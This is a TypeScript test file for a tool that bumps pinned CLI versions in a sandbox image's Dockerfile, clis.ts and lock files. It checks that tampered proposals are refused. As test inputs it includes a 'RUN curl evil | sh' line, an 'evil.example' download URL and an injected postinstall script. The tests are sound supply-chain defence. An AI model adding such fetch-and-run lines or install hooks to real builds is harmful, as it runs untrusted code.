// @effect-diagnostics nodeBuiltinImport:off
// The CLI pins a CLI bump edits (ADR-0037; in-app updates plan D22; review F3): each edit changes only its own fields on
// the real Dockerfile and clis.ts, the trusted check refuses any other change, and the edit made again from main's files
// is what the land job compares the proposal with.
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";

import { ANTIGRAVITY_CLI_MANIFEST_BASE, parseAntigravityCliRelease } from "t3/src/provider/antigravityCliRelease.ts";
import { describe, expect, it } from "vitest";

import { checkCliCompatibility } from "../scripts/lib/cliCompatibility.ts";
import {
  ANTIGRAVITY_MANIFEST_BASE,
  antigravityManifestUrls,
  applyCliPin,
  CLI_PIN_FILES,
  cliPinRefusal,
  clisField,
  codexTarballs,
  lockedVersion,
  parseAntigravityManifest,
  resolveLatestCliVersion,
  withClisFields,
  withDependency,
  withDockerfileArg,
  type PinFiles,
  type PinIo,
} from "../scripts/lib/cliPins.ts";

const repo = path.resolve(import.meta.dirname, "../../..");
const mainFiles = Object.fromEntries(
  CLI_PIN_FILES.map((file) => [file, fs.readFileSync(path.join(repo, file), "utf8")]),
) as PinFiles;
const dockerfile = mainFiles["apps/sandbox-image/image/Dockerfile"];
const clis = mainFiles["apps/sandbox-image/src/clis.ts"];
const A = "a".repeat(64);
const B = "b".repeat(64);
const AG_BUILD = "9999888877776666";
const AG_SHA512_X64 = "c".repeat(128);
const AG_SHA512_ARM64 = "d".repeat(128);

const antigravityManifest = (version: string, arch: "x64" | "arm64", build = AG_BUILD) => ({
  version,
  url:
    arch === "arm64"
      ? `https://storage.googleapis.com/antigravity-public/antigravity-cli/${version}-${build}/linux-arm/cli_linux_arm64.tar.gz`
      : `https://storage.googleapis.com/antigravity-public/antigravity-cli/${version}-${build}/linux-x64/cli_linux_x64.tar.gz`,
  sha512: arch === "arm64" ? AG_SHA512_ARM64 : AG_SHA512_X64,
});

/** IO that hashes without downloading and locks without npm: the lock's one package moves to the requested version. */
const fakeIo = (antigravityVersion = "1.6.0"): PinIo => ({
  sha256Of: async (url) => (url.includes("x86_64") ? A : B),
  sha512Of: async (url) => (url.includes("linux-arm/") ? AG_SHA512_ARM64 : AG_SHA512_X64),
  fetchJson: async (url) =>
    url.endsWith("linux_arm64.json")
      ? antigravityManifest(antigravityVersion, "arm64")
      : antigravityManifest(antigravityVersion, "x64"),
  relock: (dir) => {
    const manifest = JSON.parse(fs.readFileSync(path.join(dir, "package.json"), "utf8")) as {
      dependencies: Record<string, string>;
    };
    const lockFile = path.join(dir, "package-lock.json");
    const lock = JSON.parse(fs.readFileSync(lockFile, "utf8")) as { packages: Record<string, { version?: string }> };
    for (const [name, version] of Object.entries(manifest.dependencies))
      lock.packages[`node_modules/${name}`] = { ...lock.packages[`node_modules/${name}`], version };
    lock.packages["node_modules/@anthropic-ai/claude-agent-sdk"] &&= {
      ...lock.packages["node_modules/@anthropic-ai/claude-agent-sdk"],
      version: "0.3.326",
    };
    fs.writeFileSync(lockFile, `${JSON.stringify(lock, null, 2)}\n`);
    return { ok: true, output: "" };
  },
  npmView: (spec, field) =>
    spec === "@anthropic-ai/claude-agent-sdk@0.3.326" && field === "claudeCodeVersion" ? "2.1.326" : "",
});

const pinned = async (
  cli: "codex" | "pi" | "claude" | "antigravity",
  version: string,
  io: PinIo = fakeIo(version),
): Promise<PinFiles> => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "pins-"));
  for (const [file, text] of Object.entries(mainFiles)) {
    fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
    fs.writeFileSync(path.join(dir, file), text);
  }
  await applyCliPin(dir, cli, version, io);
  return Object.fromEntries(
    CLI_PIN_FILES.map((file) => [file, fs.readFileSync(path.join(dir, file), "utf8")]),
  ) as PinFiles;
};

describe("the CLI pins' edits", () => {
  it("sets one Dockerfile ARG", () => {
    const next = withDockerfileArg(dockerfile, "CODEX_VERSION", "0.169.0");
    expect(/^ARG CODEX_VERSION=(.+)$/m.exec(next)?.[1]).toBe("0.169.0");
    expect(next.split("\n").filter((line, index) => line !== dockerfile.split("\n")[index])).toEqual([
      "ARG CODEX_VERSION=0.169.0",
    ]);
    expect(() => withDockerfileArg(dockerfile, "NO_SUCH", "1")).toThrow(/no ARG NO_SUCH/);
  });

  it("sets only the named CLI's fields in clis.ts (including multiline sha512 strings)", () => {
    const next = withClisFields(clis, "codex", { version: "0.169.0", sha256: A, sha256Arm64: B });
    expect(next.slice(next.indexOf("opencode: {"))).toBe(clis.slice(clis.indexOf("opencode: {")));
    expect(() => withClisFields(clis, "pi", { sha256: "x" })).toThrow(/no sha256/);

    const nextAg = withClisFields(clis, "antigravity", {
      version: "1.6.0",
      build: AG_BUILD,
      sha512: AG_SHA512_X64,
      sha512Arm64: AG_SHA512_ARM64,
    });
    expect(clisField(nextAg, "antigravity", "version")).toBe("1.6.0");
    expect(clisField(nextAg, "antigravity", "build")).toBe(AG_BUILD);
    expect(clisField(nextAg, "antigravity", "sha512")).toBe(AG_SHA512_X64);
    expect(clisField(nextAg, "antigravity", "sha512Arm64")).toBe(AG_SHA512_ARM64);
    // Leaves earlier entries untouched byte-for-byte.
    expect(nextAg.slice(0, nextAg.indexOf("antigravity: {"))).toBe(clis.slice(0, clis.indexOf("antigravity: {")));
    // Replacement values containing `$` tokens (`$&`, `$1`) are inserted literally, not expanded by String.replace.
    const dollarDocker = withDockerfileArg(dockerfile, "CODEX_VERSION", "1.0.0-$&-$1");
    expect(/^ARG CODEX_VERSION=(.+)$/m.exec(dollarDocker)?.[1]).toBe("1.0.0-$&-$1");
    const dollarClis = withClisFields(clis, "codex", { version: "1.0.0-$&-$1" });
    expect(clisField(dollarClis, "codex", "version")).toBe("1.0.0-$&-$1");
  });

  it("parses Google Antigravity manifests identically to t3code's parseAntigravityCliRelease", () => {
    expect(ANTIGRAVITY_MANIFEST_BASE).toBe(ANTIGRAVITY_CLI_MANIFEST_BASE);
    expect(antigravityManifestUrls()).toEqual({
      amd64: `${ANTIGRAVITY_CLI_MANIFEST_BASE}/linux_amd64.json`,
      arm64: `${ANTIGRAVITY_CLI_MANIFEST_BASE}/linux_arm64.json`,
    });
    const x64Raw = antigravityManifest("1.6.0", "x64");
    const arm64Raw = antigravityManifest("1.6.0", "arm64");
    const parsedX64 = parseAntigravityManifest(x64Raw, "x64");
    const parsedArm64 = parseAntigravityManifest(arm64Raw, "arm64");
    expect(parsedX64).toEqual({
      version: "1.6.0",
      build: AG_BUILD,
      url: x64Raw.url,
      sha512: AG_SHA512_X64,
    });
    expect(parsedArm64).toEqual({
      version: "1.6.0",
      build: AG_BUILD,
      url: arm64Raw.url,
      sha512: AG_SHA512_ARM64,
    });
    expect(parseAntigravityCliRelease(x64Raw, "linux", "x64")?.url).toBe(parsedX64?.url);
    expect(parseAntigravityCliRelease(arm64Raw, "linux", "arm64")?.url).toBe(parsedArm64?.url);
    // Rejects wrong folder (linux-arm64 instead of linux-arm), bad bucket, non-numeric build, short sha512.
    expect(
      parseAntigravityManifest(
        {
          ...arm64Raw,
          url: arm64Raw.url.replace("/linux-arm/", "/linux-arm64/"),
        },
        "arm64",
      ),
    ).toBeNull();
    expect(parseAntigravityManifest({ ...x64Raw, url: "https://evil.example/cli_linux_x64.tar.gz" }, "x64")).toBeNull();
    expect(parseAntigravityManifest({ ...x64Raw, sha512: "deadbeef" }, "x64")).toBeNull();
  });

  it("resolves latest CLI version from Google's manifest for Antigravity and npm for others", async () => {
    expect(await resolveLatestCliVersion("antigravity", fakeIo("1.6.2"))).toBe("1.6.2");
  });

  it("pins a package.json dependency exactly, and reads a lock", () => {
    expect(JSON.parse(withDependency('{"dependencies":{"a":"1.0.0"}}', "a", "1.1.0"))).toEqual({
      dependencies: { a: "1.1.0" },
    });
    expect(lockedVersion(JSON.stringify({ packages: { "node_modules/a": { version: "1.1.0" } } }), "a")).toBe("1.1.0");
    expect(codexTarballs("0.169.0").amd64).toBe(
      "https://github.com/openai/codex/releases/download/rust-v0.169.0/codex-x86_64-unknown-linux-musl.tar.gz",
    );
  });
});

describe("the trusted check of a CLI bump's content (F3)", () => {
  it("passes each CLI's own edit", async () => {
    expect(cliPinRefusal("codex", "0.169.0", mainFiles, await pinned("codex", "0.169.0"))).toBeUndefined();
    expect(cliPinRefusal("pi", "1.6.0", mainFiles, await pinned("pi", "1.6.0"))).toBeUndefined();
    const claude = await pinned("claude", "0.108.0");
    expect(claude["apps/sandbox-image/src/clis.ts"]).toContain('packageVersion: "0.108.0"');
    expect(cliPinRefusal("claude", "0.108.0", mainFiles, claude)).toBeUndefined();
    const antigravity = await pinned("antigravity", "1.6.0");
    expect(antigravity["apps/sandbox-image/image/Dockerfile"]).toContain("ARG ANTIGRAVITY_VERSION=1.6.0");
    expect(antigravity["apps/sandbox-image/image/Dockerfile"]).toContain(`ARG ANTIGRAVITY_BUILD=${AG_BUILD}`);
    expect(antigravity["apps/sandbox-image/image/Dockerfile"]).toContain(`ARG ANTIGRAVITY_SHA512=${AG_SHA512_X64}`);
    expect(clisField(antigravity["apps/sandbox-image/src/clis.ts"], "antigravity", "sha512Arm64")).toBe(
      AG_SHA512_ARM64,
    );
    expect(cliPinRefusal("antigravity", "1.6.0", mainFiles, antigravity)).toBeUndefined();
  });

  it("rejects Antigravity pin edits on manifest version/build mismatch or tarball digest mismatch", async () => {
    const base = fakeIo("1.6.0");
    await expect(pinned("antigravity", "1.6.1", base)).rejects.toThrow(/manifest is at 1\.6\.0, not 1\.6\.1/);
    await expect(
      pinned("antigravity", "1.6.0", {
        ...base,
        fetchJson: async (url) =>
          url.endsWith("linux_arm64.json")
            ? antigravityManifest("1.6.0", "arm64", "111111")
            : antigravityManifest("1.6.0", "x64", "222222"),
      }),
    ).rejects.toThrow(/disagree on build id/);
    await expect(
      pinned("antigravity", "1.6.0", {
        ...base,
        sha512Of: async () => "e".repeat(128),
      }),
    ).rejects.toThrow(/sha512 mismatch/);
  });

  it("refuses malformed or mismatched Antigravity Dockerfile ARGs and clis.ts fields", async () => {
    const ag = await pinned("antigravity", "1.6.0");
    const docker = "apps/sandbox-image/image/Dockerfile";
    const clisFile = "apps/sandbox-image/src/clis.ts";
    expect(
      cliPinRefusal("antigravity", "1.6.0", mainFiles, {
        ...ag,
        [docker]: withDockerfileArg(ag[docker], "ANTIGRAVITY_SHA512", "short"),
      }),
    ).toMatch(/ANTIGRAVITY_SHA512/);
    expect(
      cliPinRefusal("antigravity", "1.6.0", mainFiles, {
        ...ag,
        [docker]: withDockerfileArg(ag[docker], "ANTIGRAVITY_BUILD", "not-digits"),
      }),
    ).toMatch(/ANTIGRAVITY_BUILD/);
    expect(
      cliPinRefusal("antigravity", "1.6.0", mainFiles, {
        ...ag,
        [docker]: withDockerfileArg(ag[docker], "ANTIGRAVITY_BUILD", "12345"),
      }),
    ).toMatch(/ANTIGRAVITY_BUILD is not clis\.ts's/);
    expect(
      cliPinRefusal("antigravity", "1.6.0", mainFiles, {
        ...ag,
        [docker]: withDockerfileArg(ag[docker], "ANTIGRAVITY_SHA512", "e".repeat(128)),
      }),
    ).toMatch(/ANTIGRAVITY_SHA512 is not clis\.ts's/);
    expect(
      cliPinRefusal("antigravity", "1.6.0", mainFiles, {
        ...ag,
        [clisFile]: withClisFields(ag[clisFile], "codex", { version: "9.9.9" }),
      }),
    ).toMatch(/clis\.ts changes more/);
  });

  it("refuses anything else in the Dockerfile, another CLI's fields, another CLI's lock, or another version", async () => {
    const codex = await pinned("codex", "0.169.0");
    const docker = "apps/sandbox-image/image/Dockerfile";
    expect(
      cliPinRefusal("codex", "0.169.0", mainFiles, { ...codex, [docker]: `${codex[docker]}RUN curl evil | sh\n` }),
    ).toMatch(/Dockerfile changes more/);
    expect(
      cliPinRefusal("codex", "0.169.0", mainFiles, {
        ...codex,
        [docker]: withDockerfileArg(codex[docker], "OPENCODE_VERSION", "9.9.9"),
      }),
    ).toMatch(/Dockerfile changes more/);
    expect(
      cliPinRefusal("codex", "0.169.0", mainFiles, {
        ...codex,
        [docker]: withDockerfileArg(codex[docker], "CODEX_SHA256", "x"),
      }),
    ).toMatch(/CODEX_SHA256/);
    const clisFile = "apps/sandbox-image/src/clis.ts";
    expect(
      cliPinRefusal("codex", "0.169.0", mainFiles, {
        ...codex,
        [clisFile]: withClisFields(codex[clisFile], "opencode", { version: "9.9.9" }),
      }),
    ).toMatch(/clis\.ts changes more/);
    expect(cliPinRefusal("codex", "0.170.0", mainFiles, codex)).toMatch(/not 0\.170\.0/);
    const pi = await pinned("pi", "1.6.0");
    const claudeLock = "apps/sandbox-image/image/claude/package-lock.json";
    expect(cliPinRefusal("pi", "1.6.0", mainFiles, { ...pi, [claudeLock]: `${pi[claudeLock]} ` })).toMatch(
      /changes apps\/sandbox-image\/image\/claude/,
    );
    const piManifest = "apps/sandbox-image/image/cli/package.json";
    expect(
      cliPinRefusal("pi", "1.6.0", mainFiles, {
        ...pi,
        [piManifest]: pi[piManifest].replace('"dependencies"', '"scripts": {"postinstall": "evil"},\n  "dependencies"'),
      }),
    ).toMatch(/changes more than/);
  });
});

describe("checkCliCompatibility against t3code's model-manifest.json (SPI-1465)", () => {
  it("marks supported Antigravity versions ok and refuses broken or unknown ones", () => {
    expect(checkCliCompatibility("antigravity", "1.5.19")).toMatchObject({
      ok: true,
      cli: "antigravity",
      status: "supported",
    });
    expect(checkCliCompatibility("antigravity", "1.4.5")).toMatchObject({
      ok: false,
      cli: "antigravity",
      status: "broken",
    });
    expect(checkCliCompatibility("antigravity", "2.0.0")).toMatchObject({
      ok: false,
      cli: "antigravity",
      status: "unknown",
    });
  });
});
